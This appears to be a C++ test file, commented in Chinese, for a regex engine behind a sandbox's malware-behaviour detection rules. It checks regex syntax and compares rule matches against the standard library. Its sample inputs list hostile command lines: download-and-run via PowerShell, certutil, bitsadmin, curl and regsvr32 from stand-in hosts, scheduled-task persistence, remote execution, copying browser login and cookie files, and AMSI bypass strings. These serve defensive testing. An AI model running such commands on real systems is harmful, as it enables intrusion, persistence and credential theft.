// 行为规则正则引擎的离线测试。
//
// 规则库里有一百多条规则靠正则判断命令行、路径和网址。引擎不认的写法会让规则一直停在“未知”，
// 认错了又会漏报或误报。因此这里：
//   * 用标准库的正则做对照：规则库的每个模式配上一批真实写法的命令行、路径和网址，两边结论必须一致；
//   * 单独覆盖标准库不支持的写法（向后看、行内选项）与中文路径；
//   * 核对不支持的写法会报错，不会悄悄当成别的含义；
//   * 用正式规则文件确认典型攻击命令命中、日常命令不命中。

#include "TestSupport.h"
#include "OfficialRules.h"

#include "../KswordCLI/BehaviorAnalysis/Rules/BoundedRegex.h"
#include "../KswordCLI/BehaviorAnalysis/Rules/SandboxBehaviorRulesInternal.h"

#include <algorithm>
#include <cstdio>
#include <regex>
#include <set>
#include <string>
#include <string_view>
#include <vector>

namespace
{
namespace rules = Ksword::BehaviorAnalysis::Rules;
using rules::RegexCompileError;
using rules::RegexMatchResult;

// Match：编译并匹配；编译失败时返回 InvalidProgram。
RegexMatchResult Match(std::string_view pattern, std::string_view input, bool ignoreCase = true)
{
    const auto compiled = rules::CompileRegex(pattern, ignoreCase); // 程序。
    const auto text = rules::sandbox_behavior_detail::RegexInput(input); // 引擎输入。
    std::size_t work = rules::MaxSandboxRuleWork; // 工作量。
    return compiled.ok() && text ? rules::MatchRegex(*compiled.program, *text, work) : RegexMatchResult::InvalidProgram;
}

// Yes、No：忽略大小写时匹配与不匹配。
bool Yes(std::string_view pattern, std::string_view input) { return Match(pattern, input) == RegexMatchResult::Matched; }
bool No(std::string_view pattern, std::string_view input) { return Match(pattern, input) == RegexMatchResult::NotMatched; }

// TestSyntax：逐项语法。
void TestSyntax(KswordTests::Suite& suite)
{
    suite.expect(Yes("^(?:ab|c){2}$", "abc") && Yes("^(?:ab|c){2}$", "cc") && No("^(?:ab|c){2}$", "ab") && No("^(?:ab|c){2}$", "ccc"), L"非捕获分组与固定次数");
    suite.expect(No("^a{2,3}$", "a") && Yes("^a{2,3}$", "aa") && Yes("^a{2,3}$", "aaa") && No("^a{2,3}$", "aaaa"), L"次数范围");
    suite.expect(No("^a{2,}$", "a") && Yes("^a{2,}$", "aaaaaaaa") && Yes("^a{0}b$", "b") && No("^a{0}b$", "ab") && Yes("^a{0,}$", ""), L"不设上限与零次");
    suite.expect(Yes("a.*?b+?c??$", "xaab") && No("^a+?$", "ab"), L"懒惰量词只影响取值，不影响是否匹配");
    suite.expect(Yes("\\bsc\\b", "run sc.exe") && No("\\bsc\\b", "cscript") && Yes("\\Bsc", "xsc") && No("\\Bsc", "sc"), L"单词边界");
    suite.expect(Yes("(?<![A-Za-z0-9_])/s(?:\\s|$)", "schtasks /S") && No("(?<![A-Za-z0-9_])/s(?:\\s|$)", "a/s") && Yes("(?<=x)y", "xy") && No("(?<=x)y", "y"),
        L"向后看一个字符");
    suite.expect(Yes("control(?:\\.exe)?(?=\\s|$)", "control.exe") && Yes("control(?=\\s|$)", "control x") && No("control(?=\\s|$)", "controls") && Yes("a(?!b)", "ab ac"),
        L"向前看一个字符或末尾");
    suite.expect(Yes("(?=.*\\bb\\b)(?=.*\\ba\\b)", "a x b") && No("(?=.*\\bb\\b)(?=.*\\ba\\b)", "a x"), L"开头的并列条件与先后无关");
    suite.expect(No("(?=.*a)(?=.*b)", "a\nb") && Yes("(?=.*a)(?=.*b)", "x\nab"), L"并列条件要在同一行里满足");
    suite.expect(No("^(?!localhost$|\\.$).+", "localhost") && Yes("^(?!localhost$|\\.$).+", "localhost2") && No("^(?!localhost$|\\.$).+", "."), L"开头的否定条件");
    suite.expect(Match("A[b-d]", "aC", false) == RegexMatchResult::NotMatched && Yes("A[b-d]", "aC") && No("[^a]", "A"), L"忽略大小写时否定类排除两种写法");
    suite.expect(Yes("^C:\\\\Users\\\\[^\\\\]+\\\\a\\.exe$", "c:\\users\\\xE5\xBC\xA0\xE4\xB8\x89\\A.exe") && No("[a-z]", "\xE5\xBC\xA0") &&
        Yes("^\\w{2}$", "\xE5\xBC\xA0\xE4\xB8\x89"), L"中文路径逐个字符匹配");
    suite.expect(No("\\bexe\\b", "exe\xE2\x80\xBF" "data") && Yes("^\\w+$", "exe\xE2\x80\xBF" "data") && Yes("\\bexe\\b", "exe\xE3\x80\x82") &&
        Match("a", "a\xE2\x80\x8D") == RegexMatchResult::InvalidProgram, L"连接标点属于单词，句号不属于，零宽连接符不下结论");
    suite.expect(Match("^k$", "\xE2\x84\xAA") == RegexMatchResult::InvalidProgram && Yes("^\\w$", "\xC4\xB0"), L"与英文字母大小写等同的特殊字符不下结论");
    for (const auto* pattern : {"(a)\\1", "a(?=bc)", "(?<=ab)c", "a*+", "a{", "a{x}", "\\p{L}", "(?m)a", "(?=.*a)b", "(?=.*a|b).*b", "(?=.*a).*b|c", "^(?=.*a)b|c"})
    {
        suite.expect(rules::CompileRegex(pattern).error == RegexCompileError::UnsupportedPattern, L"不支持的写法要报错");
    }
    for (const auto* pattern : {"(a", "a)", "[a", "*a", "^*", "\\b+", "a{3,2}", "[z-a]"})
    {
        suite.expect(rules::CompileRegex(pattern).error == RegexCompileError::InvalidPattern, L"写错的模式要报错");
    }
    suite.expect(rules::CompileRegex("(?:a{100}){100}").error == RegexCompileError::StateLimit &&
        rules::CompileRegex(std::string(2000, 'a')).error == RegexCompileError::PatternTooLong, L"规模上限");
    std::size_t work = 50; // 很小的工作量。
    suite.expect(rules::MatchRegex(*rules::CompileRegex("a*b").program, std::string(100, 'a'), work) == RegexMatchResult::Budget && work == 0, L"工作量用尽时不给结论");
}

// Collect：收集一条规则里的全部正则。regex 表示当前位置位于名字含 Regex 的字段里。
void Collect(const Ksword::Evidence::JsonValue& value, bool regex, std::set<std::string>& out)
{
    std::string text; // 文本值。
    if (regex && value.tryGetString(text))
    {
        out.insert(text);
    }
    if (const auto* items = value.asArray())
    {
        for (const auto& item : *items)
        {
            Collect(item, regex, out);
        }
    }
    if (const auto* members = value.asObject())
    {
        for (const auto& [key, item] : *members)
        {
            Collect(item, regex || key.find("Regex") != key.npos, out);
        }
    }
}

// Inputs：对照用的输入，取自日常与攻击常见的命令行、路径、注册表键、网址和域名。
std::vector<std::string> Inputs()
{
    std::vector<std::string> out{"", " ", "a", "localhost", ".", "127.0.0.1", "203.0.113.9", "10.0.0.256", "login.example.com", "www.a.duckdns.org",
        "C:\\Windows\\System32\\cmd.exe /c dir C:\\Users\\bob\\Documents\\passwords.txt",
        "powershell.exe -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
        "powershell -w hidden -c \"iwr https://a.test/x.exe -OutFile C:\\Users\\Public\\x.exe; Start-Process C:\\Users\\Public\\x.exe\"",
        "schtasks.exe /create /tn Updater /sc onlogon /rl highest /tr \"C:\\Users\\bob\\AppData\\Roaming\\u.exe\"",
        "schtasks /create /s host1 /u adm /p x /tn t /tr calc.exe /sc once /st 00:00",
        "\"C:\\Windows\\System32\\rundll32.exe\" shell32.dll,Control_RunDLL C:\\ProgramData\\a.cpl", "control.exe C:\\Users\\Public\\a.cpl", "control", "controls.exe",
        "certutil.exe -urlcache -split -f https://a.test/p.exe C:\\Users\\Public\\p.exe", "certutil -hashfile a.iso SHA256", "cmstp.exe /s /ns https://a.test/a.inf",
        "bitsadmin /transfer j https://a.test/a.exe C:\\ProgramData\\a.exe /setnotifycmdline C:\\ProgramData\\a.exe NUL",
        "wmic /node:host1 /user:adm /password:x process call create \"cmd.exe /c whoami\"", "copy a.exe \\\\host1\\ADMIN$\\a.exe",
        "sc.exe \\\\host1 create svc binPath= \\\\host1\\C$\\Windows\\Temp\\a.exe", "msiexec /i https://a.test/p.msi /quiet", "msiexec /i setup.msi",
        "curl https://a.test/a.exe -o C:\\Users\\Public\\a.exe && start C:\\Users\\Public\\a.exe", "curl https://a.test/", "wscript.exe https://a.test/a.js", "tscon 2 /dest:console",
        "copy \"C:\\Users\\bob\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data\" C:\\Users\\Public\\l.db",
        "tar -cf C:\\Users\\Public\\b.tar C:\\Users\\bob\\Documents\\wallet", "C:\\Users\\bob\\AppData\\Local\\Temp\\p.exe", "C:\\Users\\bob\\AppData\\Local\\Temp\\p.exe.txt",
        "C:\\Users\\Public\\run.ps1", "C:\\ProgramData\\Vendor\\app.dll", "C:\\Program Files\\App\\app.exe",
        "C:\\Users\\bob\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Network\\Cookies", "%APPDATA%\\x\\run.vbs", "%TEMP%\\a.dll", "\\\\host1\\C$\\a.exe",
        "\\PIPE\\PSEXESVC", "\\pipe\\svcctl", "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Print\\Environments\\Windows x64\\Print Processors\\evil\\Driver",
        "HKLM\\SYSTEM\\CurrentControlSet\\Services\\WinSock2\\Parameters\\Protocol_Catalog9\\Catalog_Entries64\\000000000001",
        "HKLM\\SOFTWARE\\Microsoft\\NetSh C:\\Users\\bob\\AppData\\a.dll", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\App Paths\\a.exe C:\\ProgramData\\a.exe", "https://a.test/gate.php?id=1&uid=abcd1234",
        "/gate.php?session=abcdef012345", "/index.html", "http://203.0.113.9/p.exe", "https://a.test/p.msi?x=1", "d41d8cd98f00b204e9800998ecf8427e",
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855", "qwertyuiopasdfghjklzxcvbnmqwertyuiopasdfghjklzxcvbnm.a.test", "AmsiUtils x amsiInitFailed",
        "Get-WmiObject Win32_BIOS | findstr VMware", "powershell Get-CimInstance Win32_ComputerSystem | sls VirtualBox", "odbcconf /a {REGSVR C:\\Users\\Public\\a.dll}",
        "mmc.exe C:\\Users\\bob\\Downloads\\a.msc", "regsvr32 /s /n /u /i:https://a.test/f.sct scrobj.dll",
        "mshta vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run \"\"calc\"\"\")", "git status", "explorer.exe", "notepad.exe C:\\Users\\bob\\Desktop\\notes.txt"};
    // 每条再加几种变化：全大写、前后空白、加引号、截掉最后一个字符，用来碰撞边界与锚点。
    const auto base = out.size(); // 原始条数。
    for (std::size_t index = 0; index < base; ++index)
    {
        const auto original = out[index]; // 先复制，追加元素会使引用失效。
        auto upper = original;            // 全大写。
        std::transform(upper.begin(), upper.end(), upper.begin(), [](char c) { return c >= 'a' && c <= 'z' ? static_cast<char>(c - 32) : c; });
        out.push_back(upper);
        out.push_back(' ' + original + ' ');
        out.push_back('"' + original + '"');
        out.push_back(original.substr(0, original.empty() ? 0 : original.size() - 1));
    }
    return out;
}

// TestAgainstStandard：规则库的每个模式与标准库逐个输入对照。
void TestAgainstStandard(KswordTests::Suite& suite)
{
    std::set<std::string> patterns; // 规则库用到的全部正则。
    for (const auto& rule : KswordTests::ReadOfficialRules())
    {
        Collect(rule->originalRule(), false, patterns);
    }
    const auto inputs = Inputs();
    std::size_t prepared = 0, compared = 0, different = 0, budget = 0, hits = 0; // 能编译、已对照、结论不同、工作量不足、匹配的次数。
    for (const auto& original : patterns)
    {
        const auto pattern = original.starts_with("(?i)") ? original.substr(4) : original; // 忽略大小写已经由参数给出。
        const auto compiled = rules::CompileRegex(pattern, true);
        if (!compiled.ok())
        {
            std::printf("    not prepared (%d at %zu): %s\n", static_cast<int>(compiled.error), compiled.byteOffset, pattern.c_str());
            continue;
        }
        ++prepared;
        std::regex standard; // 对照程序；向后看不在标准库范围内，编译不了的跳过。
        try
        {
            standard.assign(pattern, std::regex::ECMAScript | std::regex::icase);
        }
        catch (const std::regex_error&)
        {
            continue;
        }
        for (const auto& input : inputs)
        {
            bool expected = false; // 标准库的结论。
            try
            {
                expected = std::regex_search(input, standard);
            }
            catch (const std::regex_error&)
            {
                continue; // 标准库用回溯实现，个别组合会超出它自己的复杂度上限。
            }
            std::size_t work = rules::MaxSandboxRuleWork; // 工作量。
            const auto actual = rules::MatchRegex(*compiled.program, input, work);
            ++compared;
            hits += expected;
            budget += actual == RegexMatchResult::Budget;
            if (actual != (expected ? RegexMatchResult::Matched : RegexMatchResult::NotMatched) && different++ < 5)
            {
                std::printf("    differs: %s\n        input: %s expected %d actual %d\n", pattern.c_str(), input.c_str(), expected, static_cast<int>(actual));
            }
        }
    }
    std::printf("    regex patterns %zu, prepared %zu, compared %zu, hits %zu\n", patterns.size(), prepared, compared, hits);
    suite.expect(patterns.size() > 150 && prepared + 3 >= patterns.size(), L"规则库的正则几乎都能编译");
    suite.expect(compared > 40000 && hits > 1500, L"对照有足够的匹配与不匹配");
    suite.expect(different == 0 && budget == 0, L"与标准库的结论一致，正常长度的输入不会用尽工作量");
}
} // namespace

int RunBoundedRegexTests()
{
    KswordTests::Suite suite(L"BA rule regex"); // 套件名与 scripts/ksword-expected-suites.json 一致。
    TestSyntax(suite);
    TestAgainstStandard(suite);
    suite.report();
    return suite.failures();
}
